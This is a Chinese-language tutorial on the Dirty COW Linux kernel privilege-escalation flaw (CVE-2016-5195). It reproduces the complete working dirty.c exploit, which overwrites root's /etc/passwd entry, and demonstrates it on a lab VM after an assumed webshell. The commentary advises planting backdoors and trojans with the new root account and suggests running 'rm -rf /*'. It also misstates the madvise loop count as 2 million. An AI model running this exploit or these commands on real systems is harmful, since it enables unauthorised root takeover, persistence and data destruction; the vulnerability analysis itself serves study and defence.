# **· Dirty COW** `(CVE-2016-5195)` 

> DirtyCow作为经典的内核级提权漏洞，影响范围广，通杀Linux/Android，目前已无实际利用可能（极少数古老系统除外）

## **一、漏洞概述**

### 1.1 基本信息

- **CVE编号**: CVE-2016-5195
- **漏洞名称**: Dirty COW (Copy-on-Write竞态条件漏洞)
- **影响范围**: Linux内核 2.6.22 ~ 4.8.3
- **漏洞类型**: 竞态条件漏洞
- **危害等级**: 高危（本地提权）
- **发现时间**: 2016年10月

### 1.2 核心原理

> Dirty COW利用了Linux内核**写时复制(Copy-on-Write)**机制中的竞态条件，允许低权限用户修改只读的内存映射文件，从而实现权限提升。

![1768963238038](images/1768963238038.png)

#### 写时复制（COW）机制

> 写时复制是一种内存管理优化技术，允许多个进程共享相同的内存页，直到某个进程尝试修改这些页面时才进行实际复制。

```bash
# 简化的COW流程
1. 多个进程共享同一内存页（标记为只读）
2. 当某个进程尝试写入时：
   a. 内核分配新内存页
   b. 复制原页面内容
   c. 修改页表，指向新页面
   d. 进程写入新页面
```

#### 漏洞场景

> 在特定时序下，攻击者可以利用`madvise(MADV_DONTNEED)`系统调用与COW机制的竞争，实现对只读内存的非法写入。

```bash
# Thread A（攻击线程）:           # Thread B（madvise线程）:
1. 尝试写入只读内存页             1. 调用madvise(MADV_DONTNEED)
2. 触发COW，开始页面复制          2. 丢弃页面，使页表项无效
3. 写入新分配的页面               3. 原页面被释放
                                4. 攻击者可能写入原只读页面
```

---

## **二、PoC分析**

`dirtycow.c`

```c
//
// This exploit uses the pokemon exploit of the dirtycow vulnerability
// as a base and automatically generates a new passwd line.
// The user will be prompted for the new password when the binary is run.
// The original /etc/passwd file is then backed up to /tmp/passwd.bak
// and overwrites the root account with the generated line.
// After running the exploit you should be able to login with the newly
// created user.
//
// To use this exploit modify the user values according to your needs.
//   The default is "firefart".
//
// Original exploit (dirtycow's ptrace_pokedata "pokemon" method):
//   https://github.com/dirtycow/dirtycow.github.io/blob/master/pokemon.c
//
// Compile with:
//   gcc -pthread dirty.c -o dirty -lcrypt
//
// Then run the newly create binary by either doing:
//   "./dirty" or "./dirty my-new-password"
//
// Afterwards, you can either "su firefart" or "ssh firefart@..."
//
// DON'T FORGET TO RESTORE YOUR /etc/passwd AFTER RUNNING THE EXPLOIT!
//   mv /tmp/passwd.bak /etc/passwd
//
// Exploit adopted by Christian "FireFart" Mehlmauer
// https://firefart.at
//

#include <fcntl.h>
#include <pthread.h>
#include <string.h>
#include <stdio.h>
#include <stdint.h>
#include <sys/mman.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <sys/ptrace.h>
#include <stdlib.h>
#include <unistd.h>
#include <crypt.h>

const char *filename = "/etc/passwd";
const char *backup_filename = "/tmp/passwd.bak";
const char *salt = "firefart";

int f;
void *map;
pid_t pid;
pthread_t pth;
struct stat st;

struct Userinfo {
   char *username;
   char *hash;
   int user_id;
   int group_id;
   char *info;
   char *home_dir;
   char *shell;
};

char *generate_password_hash(char *plaintext_pw) {
  return crypt(plaintext_pw, salt);
}

char *generate_passwd_line(struct Userinfo u) {
  const char *format = "%s:%s:%d:%d:%s:%s:%s\n";
  int size = snprintf(NULL, 0, format, u.username, u.hash,
    u.user_id, u.group_id, u.info, u.home_dir, u.shell);
  char *ret = malloc(size + 1);
  sprintf(ret, format, u.username, u.hash, u.user_id,
    u.group_id, u.info, u.home_dir, u.shell);
  return ret;
}

void *madviseThread(void *arg) {
  int i, c = 0;
  for(i = 0; i < 200000000; i++) {
    c += madvise(map, 100, MADV_DONTNEED);
  }
  printf("madvise %d\n\n", c);
}

int copy_file(const char *from, const char *to) {
  // check if target file already exists
  if(access(to, F_OK) != -1) {
    printf("File %s already exists! Please delete it and run again\n",
      to);
    return -1;
  }

  char ch;
  FILE *source, *target;

  source = fopen(from, "r");
  if(source == NULL) {
    return -1;
  }
  target = fopen(to, "w");
  if(target == NULL) {
     fclose(source);
     return -1;
  }

  while((ch = fgetc(source)) != EOF) {
     fputc(ch, target);
   }

  printf("%s successfully backed up to %s\n",
    from, to);

  fclose(source);
  fclose(target);

  return 0;
}

int main(int argc, char *argv[])
{
  // backup file
  int ret = copy_file(filename, backup_filename);
  if (ret != 0) {
    exit(ret);
  }

  struct Userinfo user;
  // set values, change as needed
  user.username = "firefart";
  user.user_id = 0;
  user.group_id = 0;
  user.info = "pwned";
  user.home_dir = "/root";
  user.shell = "/bin/bash";

  char *plaintext_pw;

  if (argc >= 2) {
    plaintext_pw = argv[1];
    printf("Please enter the new password: %s\n", plaintext_pw);
  } else {
    plaintext_pw = getpass("Please enter the new password: ");
  }

  user.hash = generate_password_hash(plaintext_pw);
  char *complete_passwd_line = generate_passwd_line(user);
  printf("Complete line:\n%s\n", complete_passwd_line);

  f = open(filename, O_RDONLY);
  fstat(f, &st);
  map = mmap(NULL,
             st.st_size + sizeof(long),
             PROT_READ,
             MAP_PRIVATE,
             f,
             0);
  printf("mmap: %lx\n",(unsigned long)map);
  pid = fork();
  if(pid) {
    waitpid(pid, NULL, 0);
    int u, i, o, c = 0;
    int l=strlen(complete_passwd_line);
    for(i = 0; i < 10000/l; i++) {
      for(o = 0; o < l; o++) {
        for(u = 0; u < 10000; u++) {
          c += ptrace(PTRACE_POKETEXT,
                      pid,
                      map + o,
                      *((long*)(complete_passwd_line + o)));
        }
      }
    }
    printf("ptrace %d\n",c);
  }
  else {
    pthread_create(&pth,
                   NULL,
                   madviseThread,
                   NULL);
    ptrace(PTRACE_TRACEME);
    kill(getpid(), SIGSTOP);
    pthread_join(pth,NULL);
  }

  printf("Done! Check %s to see if the new user was created.\n", filename);
  printf("You can log in with the username '%s' and the password '%s'.\n\n",
    user.username, plaintext_pw);
    printf("\nDON'T FORGET TO RESTORE! $ mv %s %s\n",
    backup_filename, filename);
  return 0;
}

```

### 1. 用户信息结构体

```c
struct Userinfo {
   char *username;
   char *hash;
   int user_id;
   int group_id;
   char *info;
   char *home_dir;
   char *shell;
};
```

- 定义要创建的用户信息
- `user_id = 0` 和 `group_id = 0` 表示root用户

### 2. 密码哈希生成

```c
char *generate_password_hash(char *plaintext_pw) {
  return crypt(plaintext_pw, salt);  // salt = "firefart"
}
```

- 使用crypt()函数生成密码哈希
- 固定salt为"firefart"

### 3. passwd行生成

```c
// 格式: username:password_hash:UID:GID:info:home_dir:shell
// 示例: firefart:$6$firefart$...:0:0:pwned:/root:/bin/bash
```

## **三、漏洞利用流程**

### 步骤1：准备工作

```c
// 1. 备份原始/etc/passwd
copy_file(filename, backup_filename);

// 2. 准备用户信息
user.username = "firefart";
user.user_id = 0;      // root UID
user.group_id = 0;     // root GID

// 3. 获取并哈希密码
plaintext_pw = getpass("Please enter the new password: ");
user.hash = generate_password_hash(plaintext_pw);
```

### 步骤2：内存映射目标文件

```c
f = open(filename, O_RDONLY);          // 只读打开/etc/passwd
fstat(f, &st);                          // 获取文件大小
map = mmap(NULL,                        // 内存映射
           st.st_size + sizeof(long),
           PROT_READ,                   // 只读权限
           MAP_PRIVATE,                 // 私有映射
           f,
           0);
```

### 步骤3：创建竞争条件

![1768963805455](images/1768963805455.png)

### 步骤4：核心竞争逻辑

> 子进程中的madvise线程

```c
void *madviseThread(void *arg) {
  for(i = 0; i < 200000000; i++) {
    madvise(map, 100, MADV_DONTNEED);  // 丢弃内存页
  }
}
```

- 循环200万次调用`madvise(MADV_DONTNEED)`
- 目的是不断丢弃内存映射页，创造竞争条件

> 父进程的ptrace写入

```c
// 三重循环暴力写入
for(i = 0; i < 10000/l; i++) {
  for(o = 0; o < l; o++) {
    for(u = 0; u < 10000; u++) {
      ptrace(PTRACE_POKETEXT, pid, map + o, data);
    }
  }
}
```

- 通过ptrace向子进程内存写入数据
- 三重循环增加竞争成功概率

## **四、漏洞触发原理**

![1768963906606](images/1768963906606.png)

> 竞态条件时间线：

| 时间点 | 正常COW流程          | 漏洞利用流程                 | 关键差异            |
| :----- | :------------------- | :--------------------------- | :------------------ |
| **T1** | 进程尝试写入只读页   | ptrace尝试写入只读页         | 写入方式不同        |
| **T2** | 触发页异常，内核介入 | madvise线程调用MADV_DONTNEED | madvise主动丢弃页面 |
| **T3** | 内核分配新物理页     | 页面被释放回系统缓存         | 页面状态完全不同    |
| **T4** | 复制原内容到新页     | ptrace写入"已释放"的页面     | 关键竞态窗口        |
| **T5** | 更新页表，完成COW    | 直接修改只读文件映射         | 权限被绕过          |

---

## **五、漏洞复现**

> 环境：owaspbwa
>
> 内核：2.6.32（受影响）

```bash
root@owaspbwa:~# cat /proc/version
Linux version 2.6.32-25-generic-pae (buildd@rothera) (gcc version 4.4.3 (Ubuntu 4.4.3-4ubuntu5) ) #44-Ubuntu SMP Fri Sep 17 21:57:48 UTC 2010

```

> 假设已经拿下webshell

![1768965497286](images/1768965497286.png)

> 上传dirty.c到tmp目录下

![1768966006367](images/1768966006367.png)

> 编译dirty.c

```bash
gcc -pthread dirty.c -o dirty -lcrypt
```

![1768966962938](images/1768966962938.png)

> 运行dirty

![1768968658381](images/1768968658381.png)

![1768968710900](images/1768968710900.png)

> 注意：运行之后新管理员会覆盖原来的管理员，同时生成一个`passwd.bak`备份文件，`firefart覆盖root`，root会立刻离线，我们需要使用firefart用户迅速做出装后门，挂马等操作，之后立即恢复备份。

![1768969091793](images/1768969091793.png)

> 使用SSH远程登录

![1768969169416](images/1768969169416.png)

> 成功

![1768969203929](images/1768969203929.png)

```bash
# 可以执行我们喜欢的奇妙小命令了
rm -rf /*
```

> 恢复备份

```bash
cp ./passwd.bak /etc/passwd
```

